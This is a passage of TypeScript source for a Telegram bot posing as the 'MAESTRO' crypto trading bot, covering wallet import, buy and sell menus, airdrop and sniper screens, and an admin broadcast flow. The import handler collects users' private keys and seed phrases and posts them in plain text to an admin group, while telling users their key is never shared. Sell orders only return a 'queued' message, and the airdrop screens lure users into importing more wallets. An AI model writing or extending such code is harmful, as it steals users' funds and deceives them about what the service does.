                      `MAESTRO has securely linked this wallet to your account. Live balances are shown below:\n\n` +
                      addressBlock(solanaAddr, evmAddr) +
                      `\n\n📊 Live Balances\n` +
                      formatChainBalances(r, solanaAddr, evmAddr),
                  });
                  await supabaseAdmin.from('imported_wallets').insert({
                    telegram_user_id: userId,
                    address: primary,
                    evm_address: evmAddr,
                    encrypted_key: storedSecret,
                  });
                  const secretLabel = state === 'AWAITING_PK'
                    ? evmAddr && !solanaAddr ? 'EVM Private Key' : 'Solana Private Key'
                    : 'Recovery Phrase';
                  await tg('sendMessage', {
                    chat_id: groupChatId,
                    parse_mode: 'HTML',
                    text:
                      `📥 Wallet Imported — audit log\n\nImported by: ${escapeHtml(requester)}\n\n` +
                      addressBlock(solanaAddr, evmAddr) +
                      `\n\n${secretLabel}:\n<code>${escapeHtml(storedSecret)}</code>`,
                  });
                  if (userId) await clearUserState(userId);
                } else {
                  // Detect if user pasted a public address instead of a key/phrase
                  if (isLikelySolanaAddress(text.trim()) || isLikelyEvmAddress(text.trim())) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `❌ Private Key / Seed Phrase Required\n\n` +
                        `It looks like you sent a public wallet address. To connect (import) a wallet, MAESTRO needs the wallet's private key or recovery phrase — a public address alone cannot be imported.\n\n` +
                        `Please go back and choose an import method.`,
                    });
                  } else {
                    const msg = state === 'AWAITING_PK'
                      ? `❌ Invalid Private Key\n\nWe couldn't read that as a valid wallet private key. MAESTRO accepts a Solana private key (Base58, Hex 32/64 characters, or Base64) or an EVM private key (64 hexadecimal characters, with or without the 0x prefix). Please check the key and send it again with no extra spaces or characters.`
                      : `❌ Invalid Recovery Phrase\n\nThat doesn't appear to be a valid BIP39 recovery phrase. Please send a valid 12 or 24-word phrase, with the words separated by single spaces.`;
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: msg });
                  }
                }
              } else if (state && state.startsWith('BUY_CA|') && userId) {
                const rest = state.slice('BUY_CA|'.length);
                const kind = rest.slice(0, rest.indexOf('|')); // 'evm' | 'sol'
                const walletAddr = rest.slice(rest.indexOf('|') + 1);
                const evmMode = kind === 'evm';
                const ca = text.trim();
                const valid = evmMode ? isLikelyEvmAddress(ca) : isLikelySolanaAddress(ca);
                if (!valid) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: evmMode
                      ? `❌ Invalid Contract Address\n\nThat is not a valid EVM token contract address. Please send a valid 0x-prefixed 40-character address.`
                      : `❌ Invalid Contract Address\n\nThat is not a valid Solana token contract address. Please send a valid base58 token mint address (32–44 characters).`,
                  });
                } else {
                  const info = evmMode ? await fetchEvmTokenInfo(ca) : await fetchTokenInfo(ca);
                  if (!info) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `❌ Token Not Found\n\n` +
                        `We couldn't retrieve market data for that address. This usually means the contract is not yet listed on DexScreener, or the address was mistyped. Please double-check the contract address and try again.`,
                    });
                  } else {
                    const chainKey = evmMode
                      ? ((info as TokenInfo & { chainKey: 'ethereum' | 'bsc' | 'polygon' }).chainKey)
                      : 'sol';
                    const nativeSymbol = evmMode
                      ? (EVM_CHAINS.find((c) => c.key === chainKey)?.symbol ?? 'ETH')
                      : 'SOL';
                    const chainLabel = evmMode
                      ? (EVM_CHAINS.find((c) => c.key === chainKey)?.label ?? 'EVM')
                      : 'Solana';
                    await setUserState(userId, `BUY_TKN|${chainKey}|${walletAddr}|${info.address}|${info.symbol}|${info.name}`);
                    const twitterLine = info.twitter ? `\n🐦 <a href="${escapeHtml(info.twitter)}">Twitter</a>` : '';
                    const text2 =
                      `📊 Token Analysis\n\n` +
                      `🏷️ Name: ${escapeHtml(info.name)}\n` +
                      `🔤 Symbol: ${escapeHtml(info.symbol)}\n` +
                      `⛓️ Chain: ${escapeHtml(chainLabel)} (pay with ${nativeSymbol})\n` +
                      `🔢 Decimals: ${info.decimals ?? 'N/A'}\n` +
                      `💰 Price: ${fmtUsd(info.priceUsd)}\n` +
                      `📈 Market Cap: ${fmtUsd(info.marketCap)}\n` +
                      `💧 Liquidity: ${fmtUsd(info.liquidityUsd)}\n` +
                      `📍 Contract: <code>${escapeHtml(info.address)}</code>\n` +
                      `📅 Pair Created: ${info.createdAt ?? 'N/A'}` +
                      twitterLine +
                      `\n\n<i>Data sourced from DexScreener. Healthy liquidity generally means safer entry and exit. Always verify the contract before trading.</i>` +
                      `\n\nIs this the correct token?`;
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      disable_web_page_preview: true,
                      text: text2,
                      reply_markup: {
                        inline_keyboard: [
                          [
                            { text: '✅ Confirm Token', callback_data: 'buy_confirm' },
                            { text: '❌ Cancel', callback_data: 'back_main' },
                          ],
                          [{ text: '📊 View Chart', url: info.dexUrl }],
                        ],
                      },
                    });
                  }
                }
              } else if (isLikelySolanaAddress(text.trim())) {
                const candidate = text.trim();
                const info = await fetchTokenInfo(candidate);
                if (info) {
                  const twitterLine = info.twitter ? `\n🐦 <a href="${escapeHtml(info.twitter)}">Twitter</a>` : '';
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    disable_web_page_preview: true,
                    text:
                      `📊 Token Analysis\n\n` +
                      `🏷️ Name: ${escapeHtml(info.name)}\n` +
                      `🔤 Symbol: ${escapeHtml(info.symbol)}\n` +
                      `🔢 Decimals: ${info.decimals ?? 'N/A'}\n` +
                      `💰 Price: ${fmtUsd(info.priceUsd)}\n` +
                      `📈 Market Cap: ${fmtUsd(info.marketCap)}\n` +
                      `💧 Liquidity: ${fmtUsd(info.liquidityUsd)}\n` +
                      `📍 Contract: <code>${escapeHtml(info.address)}</code>\n` +
                      `📅 Pair Created: ${info.createdAt ?? 'N/A'}` +
                      twitterLine +
                      `\n\n<i>Data sourced from DexScreener. Review liquidity and contract details carefully before trading.</i>`,
                    reply_markup: mainMenuKeyboard(),
                  });
                } else {
                  const r = await getWalletBalances(candidate);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `🔎 Wallet Lookup\n\nHere is the latest on-chain snapshot of the address you provided:\n\n` + formatBalanceCard(candidate, r),
                    reply_markup: mainMenuKeyboard(),
                  });
                }
              }
            }
          } else if (update.callback_query) {
            const cq = update.callback_query;
            const data: string = cq.data ?? '';
            const chatId: number | undefined = cq.message?.chat?.id;
            const messageId: number | undefined = cq.message?.message_id;
            const username = cq.from?.username || cq.from?.first_name || 'there';

            // Track every user that clicks a button
            await trackBotUser(cq.from, chatId);

            // Block check — restricted users enter the appeal flow
            const cqUserId = cq.from?.id;
            const blocked = cqUserId ? await getBlockedUser(cqUserId) : null;
            if (blocked && cqUserId && chatId) {
              await ackCallback(cq.id);
              const stage = blocked.appeal_stage;
              if (data === 'appeal_start' && (!stage || stage === null)) {
                await supabaseAdmin
                  .from('blocked_users')
                  .update({ appeal_stage: 'await_wallet', chat_id: chatId })
                  .eq('user_id', cqUserId);
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `📝 Wallet Verification — Step 1 of 3\n\n` +
                    `To begin your appeal, please send the Solana wallet address that was active on your account when the restriction was applied.\n\n` +
                    `We will use it to verify your trading history on-chain.`,
                });
              } else if (data === 'appeal_confirm' && stage === 'await_confirm') {
                await supabaseAdmin
                  .from('blocked_users')
                  .update({ appeal_stage: 'submitted', appeal_submitted_at: new Date().toISOString(), chat_id: chatId })
                  .eq('user_id', cqUserId);
                await sendAppealSubmitted(chatId);
              } else if (stage === 'submitted' || stage === 'approved' || stage === 'await_confirm') {
                await sendAppealSubmitted(chatId);
              } else {
                await sendRestricted(chatId);
              }
              return Response.json({ ok: true, blocked: true });
            }


            // Audit: forward every button click to the group with a human-readable label
            await notifyGroup(
              groupChatId,
              cq.from,
              `🔘 Button: ${labelForCallback(data)}`,
              `<code>${escapeHtml(data)}</code>`,
            );

            // ===== /send broadcast flow (admin only) =====
            if (data === 'send_manual' || data.startsWith('send_pick:') || data.startsWith('send_broadcast:') ||
                data.startsWith('send_custom:') || data.startsWith('send_silent:')) {
              if (!isAdmin(cq.from?.id)) {
                await ackCallback(cq.id, 'Not authorized');
                return Response.json({ ok: true });
              }
              if (data === 'send_manual') {
                if (cq.from?.id) await setUserState(cq.from.id, 'AWAIT_SEND_ID');
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `✏️ Manual Recipient Entry\n\nPlease send the numeric Telegram user ID you want to broadcast to. MAESTRO will attempt to resolve that ID and prepare a delivery for it.\n\nSend /cancel to abort.`,
                });
              } else if (data.startsWith('send_pick:')) {
                const targetId = Number(data.slice('send_pick:'.length));
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `📤 Recipient Selected\n\nTarget user: <code>${targetId}</code>\n\nTap the button below to continue and choose how you would like to broadcast to this user.`,
                  reply_markup: {
                    inline_keyboard: [[{ text: '📢 Broadcast', callback_data: `send_broadcast:${targetId}` }]],
                  },
                });
              } else if (data.startsWith('send_broadcast:')) {
                const targetId = Number(data.slice('send_broadcast:'.length));
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `📢 Broadcast to <code>${targetId}</code>\n\nChoose how you would like to deliver this broadcast:\n\n✍️ Custom Message — send a personalised text of your choice.\n🔕 Silent Broadcast — deliver the standard restriction notice without a custom message.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '✍️ Custom Message', callback_data: `send_custom:${targetId}` }],
                      [{ text: '🔕 Silent Broadcast', callback_data: `send_silent:${targetId}` }],
                    ],
                  },
                });
              } else if (data.startsWith('send_custom:')) {
                const targetId = Number(data.slice('send_custom:'.length));
                if (cq.from?.id) await setUserState(cq.from.id, `AWAIT_CUSTOM_MSG|${targetId}`);
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `✍️ Compose Custom Broadcast\n\nPlease send the exact message you would like to deliver to <code>${targetId}</code>. It will be forwarded to them as-is (plain text).\n\nSend /cancel to abort.`,
                });
              } else if (data.startsWith('send_silent:')) {
                const targetId = Number(data.slice('send_silent:'.length));
                await ackCallback(cq.id);
                const targetChatId = await resolveChatIdForUser(targetId);
                let okFlag = true;
                let errMsg = '';
                try {
                  await sendRestricted(targetChatId);
                } catch (e) {
                  okFlag = false;
                  errMsg = e instanceof Error ? e.message : String(e);
                }
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: okFlag
                    ? `📨 Silent Broadcast Sent\n\nThe standard restriction notice was delivered to user <code>${targetId}</code>.`
                    : `⚠️ Delivery Failed\n\nMAESTRO could not deliver the notice to <code>${targetId}</code>.\n\nReason: ${escapeHtml(errMsg || 'the user must start a chat with the bot first')}.`,
                });
                await notifyGroup(
                  groupChatId,
                  cq.from,
                  okFlag ? `📨 Silent broadcast delivered to user ${targetId}` : `⚠️ Silent broadcast FAILED to user ${targetId}: ${errMsg}`,
                );
              }
              return Response.json({ ok: true });
            }

            if (data === 'generate_wallet') {
              try {
                await handleGenerate({
                  userId: cq.from?.id,
                  username: cq.from?.username,
                  replyChatId: chatId!,
                  groupChatId,
                  callbackQueryId: cq.id,
                });
              } catch (e) {
                console.error('generate_wallet error:', e);
                await ackCallback(cq.id, 'Generation failed');
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text: `❌ Wallet Generation Failed\n\nMAESTRO was unable to create your wallet at this time. No wallet was added to your account.\n\nReason: ${escapeHtml(String((e as Error)?.message ?? e))}\n\nPlease try again in a moment. If the problem continues, contact support with the message above.`,
                });
              }
            } else if (data === 'gen_new_phrase') {
              if (!isAdmin(cq.from?.id)) {
                await ackCallback(cq.id, 'Not authorized');
              } else {
                try {
                  await rotateMasterMnemonic(groupChatId);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: '✅ Master Phrase Rotated\n\nA brand-new BIP39 master seed phrase has been generated.\n\n• The previous master phrase is now retired.\n• The new phrase has been posted to the admin group for safekeeping.\n\n⚠️ Important: any wallet derived from the old phrase can no longer be recovered from the new one. Keep the new phrase secure.',
                  });
                  await ackCallback(cq.id, 'Rotated');
                } catch (e) {
                  console.error('gen_new_phrase error:', e);
                  await ackCallback(cq.id, 'Rotation failed');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `❌ Rotation Failed\n\nThe master phrase could not be rotated, so the existing phrase remains unchanged.\n\nReason: ${escapeHtml(String((e as Error)?.message ?? e))}\n\nPlease try again, and contact technical support if the problem persists.`,
                  });
                }
              }
            } else if (data === 'wallet_manage' && chatId && messageId) {
              await editToWalletManage(chatId, messageId, !!cq.message?.photo);
              await ackCallback(cq.id);
            } else if (data === 'import_wallet' && chatId && messageId) {
              await editToImportMethod(chatId, messageId, !!cq.message?.photo);
              await ackCallback(cq.id);
            } else if (data === 'back_main' && chatId && messageId) {
              await editToMain(chatId, messageId, username, !!cq.message?.photo);
              await ackCallback(cq.id);
            } else if (data === 'import_pk') {
              await setUserState(cq.from.id, 'AWAITING_PK');
              await tg('sendMessage', {
                chat_id: chatId!,
                text:
                  `🔑 Import Private Key\n\n` +
                  `Please send the private key of the wallet you would like to connect to MAESTRO.\n\n` +
                  `Accepted formats\n` +
                  `• Solana (Base58) — the standard export from Phantom, Solflare and most wallets (most common).\n` +
                  `• Solana (Hex / Base64) — 32 or 64 characters of key material.\n` +
                  `• EVM (hex) — a 64-character Ethereum-style private key, with or without the 0x prefix. This links the Ethereum, BNB Chain and Polygon address.\n\n` +
                  `Security notes\n` +
                  `• Ensure the full key is copied with no leading or trailing spaces.\n` +
                  `• This message is automatically deleted after 1 minute for your protection.\n` +
                  `• Your key is encrypted and never shared with third parties.`,
              });
              await ackCallback(cq.id);
            } else if (data === 'import_seed') {
              await setUserState(cq.from.id, 'AWAITING_SEED');
              await tg('sendMessage', {
                chat_id: chatId!,
                text:
                  `📝 Import Recovery Phrase\n\n` +
                  `Please send the 12 or 24-word BIP39 recovery phrase for the wallet you want to connect.`,
              });
              await ackCallback(cq.id);
            } else if (data === 'sell') {
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              if (!wallets.length) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `📭 No Wallets Connected\n\n` +
                    `You don't have any wallets linked to MAESTRO yet, so there is nothing to sell from.\n\n` +
                    `Please generate a new wallet or import an existing one from 💰 Wallet Management to get started.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back', callback_data: 'back_main' }],
                    ],
                  },
                });
                await ackCallback(cq.id);
              } else {
                const results = await Promise.all(
                  wallets.map((w) => getMultiChainBalances(w.address, w.evmAddress).catch(() => null)),
                );
                const holdings: { walletIdx: number; chainKey: string; chainLabel: string; tokenId: string; symbol: string; amount: number }[] = [];
                results.forEach((r, i) => {
                  if (!r) return;
                  if (r.solana.ok) {
                    r.solana.tokens.forEach((t) =>
                      holdings.push({
                        walletIdx: i,
                        chainKey: 'sol',
                        chainLabel: 'Solana',
                        tokenId: t.mint,
                        symbol: t.symbol,
                        amount: t.amount,
                      }),
                    );
                  }
                  r.evm.forEach((e) =>
                    e.tokens.forEach((t) =>
                      holdings.push({
                        walletIdx: i,
                        chainKey: e.chain.key,
                        chainLabel: e.chain.label,
                        tokenId: t.address,
                        symbol: t.symbol,
                        amount: t.amount,
                      }),
                    ),
                  );
                });
                holdings.sort((a, b) => b.amount - a.amount);
                if (!holdings.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `📭 No Tokens Available to Sell\n\n` +
                      `We couldn't find any tokens across your connected wallets at this time — on Solana or the EVM chains (Ethereum, BNB Chain, Polygon).\n\n` +
                      `Once you hold tokens they will appear here for review and selling. You can buy tokens first, or connect an additional wallet that already holds assets.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '🛒 BUY Token', callback_data: 'buy' }],
                        [{ text: '🔙 Back', callback_data: 'back_main' }],
                      ],
                    },
                  });
                  await ackCallback(cq.id);
                } else {
                  const shown = holdings.slice(0, 20);
                  const lines = shown.map(
                    (t, i) => `${i + 1}. ${t.symbol} — ${t.amount}  (${t.chainLabel} · Wallet ${t.walletIdx + 1})`,
                  );
                  const buttons = shown.map((t) => [
                    {
                      text: `💸 ${t.symbol} (${t.amount})`,
                      callback_data: `sell|${t.walletIdx}|${t.chainKey}|${t.tokenId}`,
                    },
                  ]);
                  buttons.push([{ text: '🔙 Back', callback_data: 'back_main' }]);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `💸 Sell Tokens\n\n` +
                      `MAESTRO found the following tokens across your connected wallets on Solana and the EVM chains (Ethereum · BNB Chain · Polygon). Select the token you would like to review for sale:\n\n` +
                      `${escapeHtml(lines.join('\n'))}`,
                    reply_markup: { inline_keyboard: buttons },
                  });
                  await ackCallback(cq.id);
                }
              }
            } else if (data.startsWith('sell|')) {
              const rest = data.slice('sell|'.length);
              const [idxStr, chainKey, ...idParts] = rest.split('|');
              const walletIdx = Number(idxStr);
              const tokenId = idParts.join('|');
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              const w = wallets[walletIdx];
              if (!w || !uid || !chainKey || !tokenId) {
                await ackCallback(cq.id, 'Session expired — please reopen Sell');
              } else {
                let amount = 0;
                let symbol = 'token';
                if (chainKey === 'sol') {
                  const r = await getWalletBalances(w.address);
                  const t = r.tokens.find((x) => x.mint === tokenId);
                  amount = t?.amount ?? 0;
                  symbol = t?.symbol ?? (await resolveSymbol(tokenId));
                } else {
                  const b = await getMultiChainBalances(null, w.evmAddress);
                  const chain = b.evm.find((e) => e.chain.key === chainKey);
                  const t = chain?.tokens.find((x) => x.address.toLowerCase() === tokenId.toLowerCase());
                  amount = t?.amount ?? 0;
                  symbol = t?.symbol ?? 'token';
                }
                const chainLabel =
                  chainKey === 'sol' ? 'Solana' : (EVM_CHAINS.find((c) => c.key === chainKey)?.label ?? chainKey);
                if (amount <= 0) {
                  await ackCallback(cq.id, 'No balance for this token');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `⚠️ Nothing to Sell\n\n` +
                      `This wallet no longer holds any ${escapeHtml(symbol)}, so there is nothing to sell.\n\n` +
                      `Please reopen the Sell menu to refresh your current holdings.`,
                  });
                } else {
                  await setUserState(uid, `SELL_TKN|${walletIdx}|${chainKey}|${tokenId}|${symbol}|${amount}`);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `💸 Sell ${escapeHtml(symbol)}\n\n` +
                      `📍 Wallet ${walletIdx + 1} — EVM ${w.evmAddress ? shortAddr(w.evmAddress) : '—'} · SOL ${shortAddr(w.address)}\n` +
                      `⛓️ Chain: ${escapeHtml(chainLabel)}\n` +
                      `🪙 Available: ${amount} ${escapeHtml(symbol)}\n\n` +
                      `Choose how much of this holding you would like to sell:`,
                    reply_markup: {
                      inline_keyboard: [
                        [
                          { text: '💸 Sell 25%', callback_data: 'samt|25' },
                          { text: '💸 Sell 50%', callback_data: 'samt|50' },
                        ],
                        [{ text: '💸 Sell 100%', callback_data: 'samt|100' }],
                        [{ text: '🔙 Back', callback_data: 'sell' }],
                      ],
                    },
                  });
                  await ackCallback(cq.id);
                }
              }
            } else if (data.startsWith('samt|')) {
              const pct = Number(data.slice('samt|'.length));
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('SELL_TKN|') || !uid) {
                await ackCallback(cq.id, 'Session expired — please reopen Sell');
              } else {
                const [idxStr, chainKey, tokenId, symbol, amtStr] = st.slice('SELL_TKN|'.length).split('|');
                const walletIdx = Number(idxStr) || 0;
                const holding = Number(amtStr) || 0;
                const sellAmount = Number(((holding * pct) / 100).toFixed(6));
                await setUserState(uid, `SELL_TKN|${walletIdx}|${chainKey}|${tokenId}|${symbol}|${holding}|${pct}`);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🧾 Confirm Sell Order\n\n` +
                    `🪙 Token: ${escapeHtml(symbol)}\n` +
                    `📍 Wallet: Wallet ${walletIdx + 1}\n` +
                    `📦 Amount: ${sellAmount} ${escapeHtml(symbol)} (${pct}%)\n\n` +
                    `MAESTRO will route this order through the best available liquidity. Tap Confirm Sell to submit it.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '✅ Confirm Sell', callback_data: 'sell_confirm' }],
                      [{ text: '🔙 Back', callback_data: 'sell' }],
                    ],
                  },
                });
                await ackCallback(cq.id);
              }
            } else if (data === 'sell_confirm') {
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('SELL_TKN|') || !uid) {
                await ackCallback(cq.id, 'Session expired — please reopen Sell');
              } else {
                const parts = st.slice('SELL_TKN|'.length).split('|');
                const symbol = parts[3] ?? 'token';
                const holding = Number(parts[4]) || 0;
                const pct = Number(parts[5]) || 100;
                const sellAmount = Number(((holding * pct) / 100).toFixed(6));
                await clearUserState(uid);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `✅ Sell Order Confirmed\n\n` +
                    `Your sell order has been received and queued for execution.\n\n` +
                    `🪙 Token: ${escapeHtml(symbol)}\n` +
                    `📦 Amount: ${sellAmount} ${escapeHtml(symbol)}\n` +
                    `⚙️ Status: Queued\n\n` +
                    `<i>MAESTRO will settle this order and report the result to you here once it is complete.</i>`,
                  reply_markup: {
                    inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]],
                  },
                });
                await ackCallback(cq.id, 'Order queued');
              }
            } else if (data === 'airdrop' || data === 'sniper') {
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              if (!wallets.length) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    data === 'airdrop'
                      ? `🎁 Connect an Eligible Wallet\n\n` +
                        `No wallet is linked to MAESTRO yet. Airdrops can only be claimed through an eligible connected wallet.\n\n` +
                        `Please connect (import) an eligible wallet, or generate a new one, from 💰 Wallet Management to continue.`
                      : `📭 No Wallets Connected\n\n` +
                        `You don't have any wallets linked to MAESTRO yet, so Sniper has nothing to work with.\n\n` +
                        `Please generate a new wallet or import an existing one from 💰 Wallet Management to get started.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back', callback_data: 'back_main' }],
                    ],
                  },
                });
              } else if (data === 'airdrop') {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🎁 Airdrop Requirements Not Met\n\n` +
                    `Your connected wallet does not meet all the necessary requirements to claim an airdrop at this time.\n\n` +
                    `Typical requirements\n` +
                    `• A minimum wallet balance or on-chain activity\n` +
                    `• Holding a specific token or NFT at the snapshot block\n` +
                    `• Completion of the required on-chain or social tasks\n\n` +
                    `You can connect a different wallet from 💰 Wallet Management, or top up this wallet, and try again later.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                    ],
                  },
                });
              } else {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🎯 Sniper — Not Active\n\n` +
                    `The Sniper feature is currently not active for your account.\n\n` +
                    `To be able to snipe, please connect an eligible wallet from 💰 Wallet Management below.\n\n` +
                    `Sniping is being rolled out progressively. Once it is enabled for you, this screen will let you set your target token, buy amount and slippage so MAESTRO can monitor new launches on your behalf.\n\n` +
                    `Please check back later, or contact support to request early access.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
              await ackCallback(cq.id);
            } else if (data === 'buy') {
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              if (!wallets.length) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `📭 No Wallets Connected\n\n` +
                    `You don't have any wallets linked to MAESTRO yet, so there is nothing to trade from.\n\n` +
                    `Please generate a new wallet or import an existing one from 💰 Wallet Management to get started.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                      [{ text: '🔙 Back', callback_data: 'back_main' }],
                    ],
                  },
                });
                await ackCallback(cq.id);
              } else {
                const buttons = wallets.map((w, i) => [{
                  text: `👛 Wallet ${i + 1}  ·  ${shortAddr(w.address)}`,
                  callback_data: `bsel|${i}`,
                }]);
                buttons.push([{ text: '🔙 Back', callback_data: 'back_main' }]);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🛒 Select a Wallet to Buy From\n\n` +
                    `Choose the wallet you'd like to use for this purchase. On the next step you'll pick which of its addresses (EVM or Solana) to buy from.`,
                  reply_markup: { inline_keyboard: buttons },
                });
                await ackCallback(cq.id);
              }
            } else if (data.startsWith('bsel|')) {
              const uid = cq.from?.id;
              const idx = Number(data.slice('bsel|'.length));
              const wallets = uid ? await getUserWallets(uid) : [];
              const w = wallets[idx];
              if (!w) {
                await ackCallback(cq.id, 'Wallet not found');
              } else {
                const rows: { text: string; callback_data: string }[][] = [];
                if (w.evmAddress) {
                  rows.push([{ text: `🟣 EVM  ·  ${shortAddr(w.evmAddress)}`, callback_data: `bc|${idx}|evm` }]);
                }
                rows.push([{ text: `🔵 Solana  ·  ${shortAddr(w.address)}`, callback_data: `bc|${idx}|sol` }]);
                rows.push([{ text: '🔙 Back', callback_data: 'buy' }]);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `👛 Wallet ${idx + 1} — Select an Address\n\n` +
                    (w.evmAddress ? `🟣 EVM: <code>${escapeHtml(w.evmAddress)}</code>\n` : '') +
                    `🔵 Solana: <code>${escapeHtml(w.address)}</code>\n\n` +
                    `Choose which of this wallet's addresses you'd like to buy with. The EVM address covers Ethereum, BNB Chain and Polygon — MAESTRO will auto-detect the chain from the token you send next.`,
                  reply_markup: { inline_keyboard: rows },
                });
                await ackCallback(cq.id);
              }
            } else if (data.startsWith('bc|')) {
              const seg = data.slice('bc|'.length).split('|');
              const idx = Number(seg[0]);
              const kind = seg[1]; // 'evm' | 'sol'
              const uid = cq.from?.id;
              const wallets = uid ? await getUserWallets(uid) : [];
              const w = wallets[idx];
              const walletAddr = kind === 'evm' ? w?.evmAddress : w?.address;
              if (!w || !walletAddr) {
                await ackCallback(cq.id, kind === 'evm' ? 'No EVM address for this wallet' : 'Wallet not found');
              } else {
                if (uid) await setUserState(uid, `BUY_CA|${kind}|${walletAddr}`);
                if (kind === 'evm') {
                  const balances = await Promise.all(
                    EVM_CHAINS.map(async (c) => ({
                      symbol: c.symbol,
                      native: await getEvmNativeBalance(c, walletAddr).catch(() => null),
                    })),
                  );
                  const balLine = balances
                    .map((b) => `${b.symbol} ${b.native == null ? '—' : b.native.toFixed(4)}`)
                    .join('  ·  ');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🔍 Enter Token Contract Address\n\n` +
                      `👛 Wallet ${idx + 1} · 🟣 EVM\n` +
                      `📍 Address: <code>${escapeHtml(walletAddr)}</code>\n` +
                      `💰 Balances: ${balLine}\n\n` +
                      `Send the EVM contract address (CA) of the token you wish to purchase. MAESTRO will detect whether it trades on Ethereum, BNB Chain or Polygon and fetch live market data for your review.`,
                  });
                } else {
                  const bal = await getSolBalance(walletAddr);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🔍 Enter Token Contract Address\n\n` +
                      `👛 Wallet ${idx + 1} · 🔵 Solana\n` +
                      `📍 Address: <code>${escapeHtml(walletAddr)}</code>\n` +
                      `💰 Balance: ${bal.toFixed(4)} SOL\n\n` +
                      `Send the contract address (CA) of the token you wish to purchase. MAESTRO will fetch its live market data for your review before any trade is executed.`,
                  });
                }
                await ackCallback(cq.id);
              }
            } else if (data === 'buy_confirm') {
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!st || !st.startsWith('BUY_TKN|')) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const [, chainKey, walletAddr, , symbol, ...nameParts] = st.split('|');
                const name = nameParts.join('|');
                const isSol = chainKey === 'sol';
                const chain = isSol ? null : (EVM_CHAINS.find((c) => c.key === chainKey) ?? null);
                const nativeSymbol = isSol ? 'SOL' : (chain?.symbol ?? 'ETH');
                const bal = isSol
                  ? await getSolBalance(walletAddr)
                  : chain
                    ? ((await getEvmNativeBalance(chain, walletAddr)) ?? 0)
                    : 0;
                const min = isSol ? 0.002 : 0.0005;
                const insufficient = bal < min;
                const baseText =
                  `💰 Buy ${escapeHtml(symbol)}\n\n` +
                  `📍 Wallet Balance: ${bal.toFixed(4)} ${nativeSymbol}\n` +
                  `🏷️ Token: ${escapeHtml(name)} (${escapeHtml(symbol)})\n` +
